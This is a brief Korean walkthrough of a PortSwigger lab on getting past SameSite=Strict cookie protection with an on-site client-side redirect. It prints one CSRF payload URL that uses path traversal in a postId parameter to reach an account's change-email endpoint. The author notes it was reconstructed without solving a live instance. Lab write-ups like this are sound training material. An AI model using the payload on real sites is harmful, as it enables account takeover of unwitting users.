# 클라이언트 측 리다이렉트로 SameSite Strict 우회하기

- 원문: [Lab](https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions/lab-samesite-strict-bypass-via-client-side-redirect)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

SameSite Strict를 사이트 내 클라이언트 리다이렉트로 우회.

## 풀이

사이트 안의 클라이언트 측 리다이렉트 가젯을 거치면 요청이 same-site로 간주된다.

```
https://VICTIM/post/comment/confirmation?postId=../../my-account/change-email?email=evil@a.com
```

(리다이렉트 가젯에 맞게 조정)

## 포인트

- 온사이트 리다이렉트를 경유해 Strict 제약을 피한다.
